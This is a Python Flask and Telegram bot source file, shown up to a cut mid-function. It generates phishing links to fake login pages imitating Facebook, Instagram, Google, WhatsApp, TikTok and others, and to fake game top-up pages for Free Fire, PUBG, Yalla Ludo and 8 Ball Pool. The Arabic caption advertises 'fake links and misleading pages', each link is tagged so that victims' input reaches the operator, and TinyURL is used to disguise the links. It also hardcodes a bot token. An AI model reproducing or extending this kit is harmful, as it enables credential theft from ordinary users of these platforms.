# language: Python, file: bot_server.py, runtime: Python 3, target: Flask + pyTelegramBotAPI
import os
import json
import time
import copy
import base64
import threading
import requests
from datetime import datetime
from flask import Flask, request
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = "1919645767:AAHQY6911NN3MfELUdpJcjOhU3f7A07z5sY"
YOUR_ID = 1299049275
IMGBB_API_KEY = os.environ.get("IMGBB_API_KEY", "").strip()
SHOW_INDEX_LOGO_BUTTON = True  # إظهار زر تغيير صورة إندكس

bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

BOT_MODE = "open"
USERS_FILE = "users.json"
INDEX_LOGOS_FILE = "index_logos.json"
BOT_CONFIG_FILE = "bot_config.json"
PENDING_LOGO_CHANGE = {}  # {chat_id: index_key}
PENDING_ADMIN_EDIT = {}  # {chat_id: {"action": "...", "target": "..."}}


def load_json_dict(filepath):
    if os.path.exists(filepath):
        try:
            with open(filepath, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data if isinstance(data, dict) else {}
        except Exception:
            return {}
    return {}


def save_json_dict(filepath, data):
    try:
        with open(filepath, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=4)
    except Exception as e:
        print(f"Error saving {filepath}: {e}")


def load_users():
    return load_json_dict(USERS_FILE)


def save_users(users):
    save_json_dict(USERS_FILE, users)


def load_custom_logos():
    return load_json_dict(INDEX_LOGOS_FILE)


def save_custom_logos(logos):
    save_json_dict(INDEX_LOGOS_FILE, logos)


# ================= المنصات =================
DEFAULT_PLATFORMS = {
    "facebook": {
        "name": "فيسبوك", "emoji": "📘", "color": "#1877f2",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/5/51/Facebook_f_logo_%282019%29.svg",
        "bg_blur": "radial-gradient(circle at 20% 20%, #1877f2 0%, transparent 55%), radial-gradient(circle at 80% 30%, #00c6ff 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0a2a66 0%, #070d1a 100%)",
        "real_url": "https://m.facebook.com"
    },
    "instagram": {
        "name": "إنستغرام", "emoji": "📸", "color": "#e1306c",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/e/e7/Instagram_logo_2016.svg",
        "bg_blur": "radial-gradient(circle at 18% 22%, #feda75 0%, transparent 50%), radial-gradient(circle at 55% 30%, #fa7e1e 0%, transparent 52%), radial-gradient(circle at 80% 45%, #d62976 0%, transparent 55%), radial-gradient(circle at 35% 85%, #962fbf 0%, #14071f 100%)",
        "real_url": "https://www.instagram.com"
    },
    "snapchat": {
        "name": "سناب شات", "emoji": "👻", "color": "#d4b800",
        "logo": "https://upload.wikimedia.org/wikipedia/en/c/c4/Snapchat_logo.svg",
        "bg_blur": "radial-gradient(circle at 25% 25%, #fffc00 0%, transparent 55%), radial-gradient(circle at 78% 35%, #ffe600 0%, transparent 55%), radial-gradient(circle at 50% 85%, #b89b00 0%, #1c1803 100%)",
        "real_url": "https://web.snapchat.com"
    },
    "telegram": {
        "name": "تيليجرام", "emoji": "✈️", "color": "#0088cc",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/8/82/Telegram_logo.svg",
        "bg_blur": "radial-gradient(circle at 22% 25%, #2aabee 0%, transparent 55%), radial-gradient(circle at 80% 30%, #229ed9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0b4f75 0%, #06141f 100%)",
        "real_url": "https://web.telegram.org"
    },
    "tiktok": {
        "name": "تيك توك", "emoji": "🎵", "color": "#fe2c55",
        "logo": "https://upload.wikimedia.org/wikipedia/en/a/a9/TikTok_logo.svg",
        "bg_blur": "radial-gradient(circle at 22% 25%, #25f4ee 0%, transparent 52%), radial-gradient(circle at 80% 35%, #fe2c55 0%, transparent 55%), radial-gradient(circle at 50% 85%, #ff0050 0%, #09090d 100%)",
        "real_url": "https://www.tiktok.com"
    },
    "whatsapp": {
        "name": "واتساب", "emoji": "💚", "color": "#25d366",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6b/WhatsApp.svg",
        "bg_blur": "radial-gradient(circle at 20% 25%, #25d366 0%, transparent 55%), radial-gradient(circle at 80% 30%, #128c7e 0%, transparent 55%), radial-gradient(circle at 50% 85%, #075e54 0%, #051411 100%)",
        "real_url": "https://web.whatsapp.com"
    },
    "twitter": {
        "name": "تويتر (X)", "emoji": "🐦", "color": "#1da1f2",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/6/6f/Logo_of_Twitter.svg",
        "bg_blur": "radial-gradient(circle at 25% 25%, #1da1f2 0%, transparent 55%), radial-gradient(circle at 78% 35%, #71c9f8 0%, transparent 55%), radial-gradient(circle at 50% 85%, #0d47a1 0%, #07111e 100%)",
        "real_url": "https://twitter.com"
    },
    "youtube": {
        "name": "يوتيوب", "emoji": "▶️", "color": "#ff0000",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/0/09/YouTube_full-color_icon_%282017%29.svg",
        "bg_blur": "radial-gradient(circle at 25% 25%, #ff0000 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff5e3a 0%, transparent 55%), radial-gradient(circle at 50% 85%, #7a0000 0%, #140505 100%)",
        "real_url": "https://m.youtube.com"
    },
    "linkedin": {
        "name": "لينكد إن", "emoji": "💼", "color": "#0a66c2",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/c/ca/LinkedIn_logo_initials.png",
        "bg_blur": "radial-gradient(circle at 25% 25%, #0a66c2 0%, transparent 55%), radial-gradient(circle at 80% 35%, #378fe9 0%, transparent 55%), radial-gradient(circle at 50% 85%, #063566 0%, #050d17 100%)",
        "real_url": "https://www.linkedin.com"
    },
    "pinterest": {
        "name": "بنترست", "emoji": "📍", "color": "#e60023",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/0/08/Pinterest-logo.png",
        "bg_blur": "radial-gradient(circle at 25% 25%, #e60023 0%, transparent 55%), radial-gradient(circle at 80% 35%, #ff4d6d 0%, transparent 55%), radial-gradient(circle at 50% 85%, #780012 0%, #140407 100%)",
        "real_url": "https://www.pinterest.com"
    },
    "google": {
        "name": "جوجل", "emoji": "🔍", "color": "#4285f4",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/5/53/Google_%22G%22_Logo.svg",
        "bg_blur": "radial-gradient(circle at 20% 20%, #4285f4 0%, transparent 48%), radial-gradient(circle at 80% 25%, #ea4335 0%, transparent 48%), radial-gradient(circle at 75% 80%, #fbbc05 0%, transparent 50%), radial-gradient(circle at 25% 80%, #34a853 0%, #0b101b 100%)",
        "real_url": "https://accounts.google.com"
    }
}

# ================= الإندكسات الرسمية =================
DEFAULT_INDEXES = {
    "freefire": {
        "name": "إندكس فري فاير",
        "short_name": "فري فاير",
        "emoji": "🔥",
        "color": "#ff6600",
        "page_bg": "linear-gradient(160deg, #ff7b00 0%, #d93800 55%, #2b0b00 100%)",
        "card_bg": "#18100c",
        "card_border": "#ff6600",
        "text_color": "#ffffff",
        "input_bg": "#261913",
        "input_border": "#5c341e",
        "reward": "💎 شحن جواهر فري فاير الرسمي",
        "logo": "",
        "real_url": "https://reward.ff.garena.com"
    },
    "pubg": {
        "name": "إندكس ببجي",
        "short_name": "ببجي",
        "emoji": "🎯",
        "color": "#f59e0b",
        "page_bg": "linear-gradient(160deg, #272216 0%, #14120c 60%, #090806 100%)",
        "card_bg": "#17150f",
        "card_border": "#f59e0b",
        "text_color": "#ffffff",
        "input_bg": "#242118",
        "input_border": "#574923",
        "reward": "🪙 شحن شدات ببجي موبايل الرسمي (UC)",
        "logo": "",
        "real_url": "https://www.midasbuy.com"
    },
    "yallaludo": {
        "name": "إندكس يلا لودو",
        "short_name": "يلا لودو",
        "emoji": "🎲",
        "color": "#7c3aed",
        "page_bg": "linear-gradient(160deg, #6d28d9 0%, #3b0764 60%, #140524 100%)",
        "card_bg": "#190c2b",
        "card_border": "#9333ea",
        "text_color": "#ffffff",
        "input_bg": "#271342",
        "input_border": "#5b21b6",
        "reward": "💎 شحن ألماس وذهب يلا لودو الرسمي",
        "logo": "",
        "real_url": "https://www.yallaludo.com"
    },
    "billiards": {
        "name": "إندكس 8Ball Pool بلياردو",
        "short_name": "8Ball Pool بلياردو",
        "emoji": "🎱",
        "color": "#059669",
        "page_bg": "linear-gradient(160deg, #047857 0%, #064e3b 60%, #021a13 100%)",
        "card_bg": "#081f18",
        "card_border": "#10b981",
        "text_color": "#ffffff",
        "input_bg": "#0e3026",
        "input_border": "#1f6650",
        "reward": "💰 شحن عملات 8Ball Pool بلياردو الرسمي",
        "logo": "",
        "real_url": "https://8ballpool.com"
    }
}

DEFAULT_WELCOME_PHOTO = "https://i.ibb.co/LjjzzT1/953f97aa766821f7bd75da0117a12656.jpg"
DEFAULT_WELCOME_CAPTION = (
    "💀 <b>[ 𝗦𝗬𝗦𝗧𝗘𝗠 // 𝗚𝗛𝗢𝗦𝗧 𝗟𝗜𝗡𝗞 ]</b> 💀\n"
    "⚡ <code>[STATUS: ONLINE]</code> • <code>[CIPHER_NODE: 0x7A9F]</code> • <code>[TUNNEL: LOCKED]</code>\n\n"
    "🕶️ <b>منظومة الروابط المزوّرة والصفحات المضلِّلة</b>\n"
    "🕸️ إنشاء واجهات دخول مزيّفة للمنصات والإندكسات بدقة متناهية، مع توجيه المدخلات عبر مسار مشفّر مباشرة إلى وجهتك المحددة.\n\n"
    "📡 <code>0x52 0x45 0x41 0x44 0x59 ➔ 0x45 0x58 0x45 0x43</code>\n"
    "🧬 هذا يوزري للتواصل المباشر: @salahhakers\n"
    "🛡️ اختر الهدف أو ادخل إلى <b>إندكسات</b> من لوحة الأوامر بالأسفل لبدء التوليد 👇"
)


def build_default_config():
    return {
        "photo_url": DEFAULT_WELCOME_PHOTO,
        "caption": DEFAULT_WELCOME_CAPTION,
        "show_index_logo_button": SHOW_INDEX_LOGO_BUTTON,
        "platforms": copy.deepcopy(DEFAULT_PLATFORMS),
        "indexes": copy.deepcopy(DEFAULT_INDEXES)
    }


def load_bot_config():
    cfg = build_default_config()
    saved = load_json_dict(BOT_CONFIG_FILE)

    if isinstance(saved.get("photo_url"), str) and saved["photo_url"].strip():
        cfg["photo_url"] = saved["photo_url"].strip()
    if isinstance(saved.get("caption"), str) and saved["caption"].strip():
        cfg["caption"] = saved["caption"]
    if isinstance(saved.get("show_index_logo_button"), bool):
        cfg["show_index_logo_button"] = saved["show_index_logo_button"]

    saved_platforms = saved.get("platforms")
    if isinstance(saved_platforms, dict):
        for key, overrides in saved_platforms.items():
            if key in cfg["platforms"] and isinstance(overrides, dict):
                cfg["platforms"][key].update(overrides)

    saved_indexes = saved.get("indexes")
    if isinstance(saved_indexes, dict):
        for key, overrides in saved_indexes.items():
            if key in cfg["indexes"] and isinstance(overrides, dict):
                cfg["indexes"][key].update(overrides)

    custom_logos = load_custom_logos()
    for key, logo_val in custom_logos.items():
        if key in cfg["indexes"] and isinstance(logo_val, str) and logo_val.strip():
            cfg["indexes"][key]["logo"] = logo_val.strip()

    return cfg


def save_bot_config(cfg):
    save_json_dict(BOT_CONFIG_FILE, cfg)
    custom_logos = load_custom_logos()
    for key, info in cfg.get("indexes", {}).items():
        if info.get("logo"):
            custom_logos[key] = info["logo"]
    save_custom_logos(custom_logos)


def get_runtime_data():
    cfg = load_bot_config()
    platforms = cfg["platforms"]
    indexes = cfg["indexes"]
    all_items = {**platforms, **indexes}
    return cfg, platforms, indexes, all_items


PLATFORMS = DEFAULT_PLATFORMS
INDEXES = DEFAULT_INDEXES
ALL_ITEMS = {**PLATFORMS, **INDEXES}


def get_effective_logo(page, all_items=None, indexes=None):
    if all_items is None or indexes is None:
        _, _, indexes, all_items = get_runtime_data()
    info = all_items.get(page, {})
    if page in indexes:
        custom_logos = load_custom_logos()
        custom_val = custom_logos.get(page, "").strip()
        if custom_val:
            return custom_val
    return info.get("logo", "").strip()


# ================= كود البوت =================
def encode_payload(page, chat_id):
    data = {"page": page, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()


def decode_payload(t):
    try:
        return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except Exception:
        return None


def shorten_url(url):
    try:
        res = requests.get(f"https://tinyurl.com/api-create.php?url={url}", timeout=5)
        if res.status_code == 200:
            return res.text
    except Exception:
        pass
    return url


def build_link_message(page, chat_id, all_items=None):
    if all_items is None:
        _, _, _, all_items = get_runtime_data()
    info = all_items[page]
    token = encode_payload(page, chat_id)
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    long_link = f"{base_url}/p/{page}?t={token}"
    text = (
        f"💀 <b>[ 𝗟𝗜𝗡𝗞 // 𝗚𝗘𝗡𝗘𝗥𝗔𝗧𝗘𝗗 ]</b>\n\n"
        f"{info['emoji']} الهدف: <b>{info['name']}</b>\n\n"
        f"🔗 <code>{long_link}</code>\n\n"
        f"<i>اضغط على (اختصار الرابط) لتمريره عبر رابط مختصر.</i>"
    )
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=long_link))
    kb.add(InlineKeyboardButton("✂️ اختصار الرابط", callback_data=f"short_{page}"))
    return text, kb


def render_badge_html(page, info, is_index=False, all_items=None, indexes=None):
    wrap_style = (
        "background:#ffffff;border:2px solid rgba(255,255,255,0.22);box-shadow:0 4px 12px rgba(0,0,0,0.35);"
        if is_index else
        "background:rgba(255,255,255,0.16);border:1px solid rgba(255,255,255,0.35);"
    )
    logo_src = get_effective_logo(page, all_items=all_items, indexes=indexes)
    img_tag = (
        f"<img src=\"{logo_src}\" class='logo' "
        f"onerror=\"this.style.display='none';document.getElementById('fbEmoji').style.display='inline-block';\">"
        f"<span id='fbEmoji' style='display:none;font-size:44px;line-height:1;'>{info['emoji']}</span>"
        if logo_src else
        f"<span style='font-size:44px;line-height:1;'>{info['emoji']}</span>"
    )
    return f"<div class='badge-wrap' style='{wrap_style}'>{img_tag}</div>"


def download_telegram_photo_bytes(photo_list):
    file_id = photo_list[-1].file_id
    file_info = bot.get_file(file_id)
    file_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_info.file_path}"
    resp = requests.get(file_url, timeout=15)
    resp.raise_for_status()
    ext = os.path.splitext(file_info.file_path)[1].lower()
    mime = "image/png" if ext == ".png" else "image/jpeg"
    return resp.content, mime


def resolve_uploaded_logo(photo_list):
    raw_bytes, mime = download_telegram_photo_bytes(photo_list)
    b64_str = base64.b64encode(raw_bytes).decode("utf-8")

    if IMGBB_API_KEY:
        try:
            r = requests.post(
                "https://api.imgbb.com/1/upload",
                data={"key": IMGBB_API_KEY, "image": b64_str},
                timeout=20
            )
            r.raise_for_status()
            payload = r.json()
            direct_url = (payload.get("data") or {}).get("url", "").strip()
            if direct_url:
                return direct_url, True
        except Exception as e:
            print(f"ImgBB upload failed, fallback to data URI: {e}")

    return f"data:{mime};base64,{b64_str}", False


def build_admin_inline_keyboard(cfg):
    toggle_label = "👁️ إخفاء زر صورة الإندكس" if cfg.get("show_index_logo_button", True) else "👁️ إظهار زر صورة الإندكس"
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🖼️ تغيير صورة الترحيب", callback_data="adm_set_welcome_photo"),
        InlineKeyboardButton("✍️ تغيير نص الترحيب", callback_data="adm_set_welcome_text"),
        InlineKeyboardButton("🎮 تعديل الإندكسات", callback_data="adm_menu_indexes"),
        InlineKeyboardButton("🌐 تعديل المنصات", callback_data="adm_menu_platforms"),
        InlineKeyboardButton(toggle_label, callback_data="adm_toggle_logo_btn"),
        InlineKeyboardButton("🔄 استعادة الافتراضي", callback_data="adm_reset_default")
    )
    return kb


def send_admin_panel(chat_id):
    cfg, _, _, _ = get_runtime_data()
    btn_status = "ظاهر ✅" if cfg.get("show_index_logo_button", True) else "مخفي 🙈"
    text = (
        "⚙️ <b>لوحة التحكم الكاملة</b>\n\n"
        "يمكنك التحكم بحالة البوت من الكيبورد بالأسفل، أو تعديل إعدادات البوت والروابط والصور من الأزرار التالية 👇\n\n"
        f"• زر تغيير صورة الإندكس: <b>{btn_status}</b>"
    )
    bot.send_message(chat_id, text, parse_mode="HTML", reply_markup=build_admin_inline_keyboard(cfg))


# ================= لوحة التحكم =================
@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() in ["لوحة التحكم", "التحكم"] and m.from_user and m.from_user.id == YOUR_ID)
def control_panel(m):
    PENDING_LOGO_CHANGE.pop(m.chat.id, None)
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    text = "⚙️ <b>مرحباً بك في لوحة التحكم</b>\n\nيمكنك التحكم بحالة البوت من الأزرار بالأسفل 👇"
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add(
        KeyboardButton("🔒 قفل البوت"),
        KeyboardButton("🔓 فتح البوت"),
        KeyboardButton("🚧 وضع الصيانة"),
        KeyboardButton("📊 الإحصائيات")
    )
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)
    send_admin_panel(m.chat.id)


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "📊 الإحصائيات" and m.from_user and m.from_user.id == YOUR_ID)
def show_stats(m):
    users = load_users()
    count = len(users)
    text = f"📊 <b>إحصائيات البوت:</b>\n\n👥 عدد الأشخاص الذين دخلوا البوت: <b>{count}</b>"
    bot.send_message(m.chat.id, text, parse_mode="HTML")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔒 قفل البوت" and m.from_user and m.from_user.id == YOUR_ID)
def lock_bot(m):
    global BOT_MODE
    BOT_MODE = "locked"
    bot.send_message(m.chat.id, "🔒 تم قفل البوت. الآن لا يمكن لأحد استخدامه غيرك.")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🚧 وضع الصيانة" and m.from_user and m.from_user.id == YOUR_ID)
def maintenance_bot(m):
    global BOT_MODE
    BOT_MODE = "maintenance"
    bot.send_message(m.chat.id, "🚧 تم تفعيل وضع الصيانة. الآن البوت يظهر للجميع كأنه في صيانة.")


@bot.message_handler(func=lambda m: bool(m.text) and m.text.strip() == "🔓 فتح البوت" and m.from_user and m.from_user.id == YOUR_ID)
def unlock_bot(m):
    global BOT_MODE
    BOT_MODE = "open"
    bot.send_message(m.chat.id, "🔓 تم فتح البوت للجميع. الآن يمكن لأي شخص استخدامه.")


# ================= أوامر التعديل من داخل البوت (للأدمن فقط) =================
@bot.callback_query_handler(func=lambda call: call.data.startswith("adm_"))
def callback_admin_actions(call):
    if call.from_user.id != YOUR_ID:
        bot.answer_callback_query(call.id, "⛔ هذا القسم مخصص للإدارة فقط.")
        return

    chat_id = call.message.chat.id
    cfg, platforms, indexes, _ = get_runtime_data()
    data = call.data

    if data == "adm_back":
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "↩️ العودة للوحة التحكم")
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="⚙️ <b>لوحة التحكم الكاملة</b>\n\nاختر القسم الذي تريد تعديله 👇",
            parse_mode="HTML",
            reply_markup=build_admin_inline_keyboard(cfg)
        )
        return

    if data == "adm_set_welcome_photo":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_photo"}
        bot.answer_callback_query(call.id, "🖼️ جاهز لاستقبال صورة الترحيب")
        bot.send_message(
            chat_id,
            "🖼️ <b>تغيير الصورة الترحيبية</b>\n\n"
            "أرسل الآن <b>الصورة مباشرة</b> في الرسالة التالية (أو أرسل رابط صورة مباشر يبدأ بـ <code>https://</code>).",
            parse_mode="HTML"
        )
        return

    if data == "adm_set_welcome_text":
        PENDING_ADMIN_EDIT[chat_id] = {"action": "welcome_text"}
        bot.answer_callback_query(call.id, "✍️ جاهز لاستقبال نص الترحيب")
        bot.send_message(
            chat_id,
            "✍️ <b>تغيير نص رسالة الترحيب</b>\n\n"
            "أرسل الآن النص الترحيبي الجديد (يمكنك استخدام وسوم <code>HTML</code> مثل <code>&lt;b&gt;</code> و<code>&lt;code&gt;</code>).",
            parse_mode="HTML"
        )
        return

    if data == "adm_toggle_logo_btn":
        current_val = cfg.get("show_index_logo_button", True)
        cfg["show_index_logo_button"] = not current_val
        save_bot_config(cfg)
        status_msg = "تم إظهار زر تغيير صورة الإندكس ✅" if cfg["show_index_logo_button"] else "تم إخفاء زر تغيير صورة الإندكس 🙈"
        bot.answer_callback_query(call.id, status_msg)
        bot.edit_message_reply_markup(
            chat_id=chat_id,
            message_id=call.message.message_id,
            reply_markup=build_admin_inline_keyboard(cfg)
        )
        return

    if data == "adm_reset_default":
        fresh_cfg = build_default_config()
        save_bot_config(fresh_cfg)
        PENDING_ADMIN_EDIT.pop(chat_id, None)
        bot.answer_callback_query(call.id, "🔄 تمت استعادة الإعدادات الافتراضية")
        bot.send_message(chat_id, "🔄 تم استعادة جميع النصوص والروابط والإعدادات إلى حالتها الافتراضية.")
        return

    if data == "adm_menu_indexes":
        bot.answer_callback_query(call.id, "🎮 اختر الإندكس")
        kb = InlineKeyboardMarkup(row_width=2)
        for key, info in indexes.items():
            kb.add(InlineKeyboardButton(f"{info['emoji']} {info['short_name']}", callback_data=f"adm_pick_idx_{key}"))
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="🎮 <b>اختر الإندكس الذي تريد تعديله:</b>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("adm_pick_idx_"):
        idx_key = data.replace("adm_pick_idx_", "")
        if idx_key not in indexes:
            bot.answer_callback_query(call.id, "❌ إندكس غير موجود.")
            return
        info = indexes[idx_key]
        bot.answer_callback_query(call.id, f"تعديل {info['short_name']}")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("🖼️ تغيير الصورة", callback_data=f"adm_idx_logo_{idx_key}"),
            InlineKeyboardButton("🎁 تغيير نص المكافأة", callback_data=f"adm_idx_reward_{idx_key}"),
            InlineKeyboardButton("🔗 تغيير رابط التوجيه الحقيقي", callback_data=f"adm_idx_url_{idx_key}"),
            InlineKeyboardButton("↩️ رجوع للإندكسات", callback_data="adm_menu_indexes")
        )
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text=(
                f"{info['emoji']} <b>إعدادات {info['name']}</b>\n\n"
                f"• المكافأة الحالية: <code>{info['reward']}</code>\n"
                f"• رابط التحويل: <code>{info['real_url']}</code>\n"
                f"• الصورة: <code>{info.get('logo') or 'غير محددة'}</code>"
            ),
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("adm_idx_logo_"):
        idx_key = data.replace("adm_idx_logo_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_logo", "target": idx_key}
            bot.answer_callback_query(call.id, "✅ جاهز لاستقبال الصورة")
            bot.send_message(
                chat_id,
                f"🖼️ <b>تغيير صورة {indexes[idx_key]['name']}</b>\n\n"
                f"أرسل <b>الصورة مباشرة</b> أو رابط صورة يبدأ بـ <code>https://</code>.",
                parse_mode="HTML"
            )
        return

    if data.startswith("adm_idx_reward_"):
        idx_key = data.replace("adm_idx_reward_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_reward", "target": idx_key}
            bot.answer_callback_query(call.id, "🎁 جاهز لاستقبال نص المكافأة")
            bot.send_message(
                chat_id,
                f"🎁 <b>تغيير نص المكافأة لـ {indexes[idx_key]['name']}</b>\n\n"
                f"أرسل النص الجديد الآن:",
                parse_mode="HTML"
            )
        return

    if data.startswith("adm_idx_url_"):
        idx_key = data.replace("adm_idx_url_", "")
        if idx_key in indexes:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "index_url", "target": idx_key}
            bot.answer_callback_query(call.id, "🔗 جاهز لاستقبال الرابط")
            bot.send_message(
                chat_id,
                f"🔗 <b>تغيير رابط التحويل لـ {indexes[idx_key]['name']}</b>\n\n"
                f"أرسل الرابط الجديد الذي يبدأ بـ <code>https://</code>:",
                parse_mode="HTML"
            )
        return

    if data == "adm_menu_platforms":
        bot.answer_callback_query(call.id, "🌐 اختر المنصة")
        kb = InlineKeyboardMarkup(row_width=2)
        for key, info in platforms.items():
            kb.add(InlineKeyboardButton(f"{info['emoji']} {info['name']}", callback_data=f"adm_pick_plt_{key}"))
        kb.add(InlineKeyboardButton("↩️ رجوع", callback_data="adm_back"))
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text="🌐 <b>اختر المنصة التي تريد تعديلها:</b>",
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("adm_pick_plt_"):
        plt_key = data.replace("adm_pick_plt_", "")
        if plt_key not in platforms:
            bot.answer_callback_query(call.id, "❌ منصة غير موجودة.")
            return
        info = platforms[plt_key]
        bot.answer_callback_query(call.id, f"تعديل {info['name']}")
        kb = InlineKeyboardMarkup(row_width=1)
        kb.add(
            InlineKeyboardButton("🔗 تغيير رابط التوجيه الحقيقي", callback_data=f"adm_plt_url_{plt_key}"),
            InlineKeyboardButton("🖼️ تغيير شعار المنصة", callback_data=f"adm_plt_logo_{plt_key}"),
            InlineKeyboardButton("↩️ رجوع للمنصات", callback_data="adm_menu_platforms")
        )
        bot.edit_message_text(
            chat_id=chat_id,
            message_id=call.message.message_id,
            text=(
                f"{info['emoji']} <b>إعدادات {info['name']}</b>\n\n"
                f"• رابط التحويل: <code>{info['real_url']}</code>\n"
                f"• الشعار: <code>{info.get('logo') or 'غير محدد'}</code>"
            ),
            parse_mode="HTML",
            reply_markup=kb
        )
        return

    if data.startswith("adm_plt_url_"):
        plt_key = data.replace("adm_plt_url_", "")
        if plt_key in platforms:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "platform_url", "target": plt_key}
            bot.answer_callback_query(call.id, "🔗 جاهز لاستقبال الرابط")
            bot.send_message(
                chat_id,
                f"🔗 <b>تغيير رابط التحويل لـ {platforms[plt_key]['name']}</b>\n\n"
                f"أرسل الرابط الجديد الذي يبدأ بـ <code>https://</code>:",
                parse_mode="HTML"
            )
        return

    if data.startswith("adm_plt_logo_"):
        plt_key = data.replace("adm_plt_logo_", "")
        if plt_key in platforms:
            PENDING_ADMIN_EDIT[chat_id] = {"action": "platform_logo", "target": plt_key}
            bot.answer_callback_query(call.id, "🖼️ جاهز لاستقبال الشعار")
            bot.send_message(
                chat_id,
                f"🖼️ <b>تغيير شعار {platforms[plt_key]['name']}</b>\n\n"
                f"أرسل <b>الصورة مباشرة</b> أو رابط صورة يبدأ بـ <code>https://</code>.",
                parse_mode="HTML"
            )
        return


# ================= أوامر البوت الأساسية =================
@bot.message_handler(commands=["start"])
def start(m):
    PENDING_LOGO_CHANGE.pop(m.chat.id, None)
    PENDING_ADMIN_EDIT.pop(m.chat.id, None)
    if m.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            bot.send_message(m.chat.id, "⛔ عذراً، البوت مغلق حالياً من قبل الإدارة.")
            return
        elif BOT_MODE == "maintenance":
            bot.send_message(m.chat.id, "🚧 عذراً، البوت في وضع الصيانة حالياً. يرجى المحاولة لاحقاً.")
            return

    users = load_users()
    user_id_str = str(m.chat.id)

    if user_id_str not in users and m.chat.id != YOUR_ID:
        users[user_id_str] = {
            "name": m.from_user.first_name,
            "username": f"@{m.from_user.username}" if m.from_user.username else "لا يوجد",
            "date": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        }
        save_users(users)

        notify_msg = (
            f"🔔 <b>دخل شخص جديد للبوت!</b>\n\n"
            f"👤 الاسم: <b>{m.from_user.first_name}</b>\n"
            f"🆔 الإيدي: <code>{m.chat.id}</code>\n"
            f"🔗 اليوزر: {users[user_id_str]['username']}"
        )
        try:
            bot.send_message(YOUR_ID, notify_msg, parse_mode="HTML")
        except Exception:
            pass

    cfg, platforms, _, _ = get_runtime_data()
    PHOTO_URL = cfg.get("photo_url") or DEFAULT_WELCOME_PHOTO
    caption = cfg.get("caption") or DEFAULT_WELCOME_CAPTION

    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    buttons = [KeyboardButton(f"{info['emoji']} {info['name']}") for info in platforms.values()]
    buttons.append(KeyboardButton("🎮 إندكسات"))
    kb.add(*buttons)

    try:
        bot.send_photo(m.chat.id, photo=PHOTO_URL, caption=caption, parse_mode="HTML", reply_markup=kb)
    except Exception:
        bot.send_message(m.chat.id, caption, parse_mode="HTML", reply_markup=kb)


@bot.message_handler(func=lambda m: bool(m.text) and "إندكسات" in m.text)
def show_indexes_menu(m):
    if m.chat.id != YOUR_ID:
        if BOT_MODE == "locked":
            return
        elif BOT_MODE == "maintenance":
            bot.send_message(m.chat.id, "🚧 البوت في وضع الصيانة.")
            return

    cfg, _, _, _ = get_runtime_data()
    show_btn = cfg.get("show_index_logo_button", SHOW_INDEX_LOGO_BUTTON)

    text = (
        "🎮 <b>قسم الإندكسات الرسمية (صفحات الشحن)</b>\n\n"
        "اختر اللعبة التي تريد توليد رابط شحن لها:\n"
        "• 🔥 فري فاير\n"
        "• 🎯 ببجي\n"
        "• 🎲 يلا لودو\n"
        "• 🎱 8Ball Pool بلياردو"
    )
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("🔥 إندكس فري فاير", callback_data="genidx_freefire"),
        InlineKeyboardButton("🎯 إندكس ببجي", callback_data="genidx_pubg"),
        InlineKeyboardButton("🎲 إندكس يلا لودو", callback_data="genidx_yallaludo"),
        InlineKeyboardButton("🎱 إندكس 8Ball Pool بلياردو", callback_data="genidx_billiards")
    )
    if show_btn:
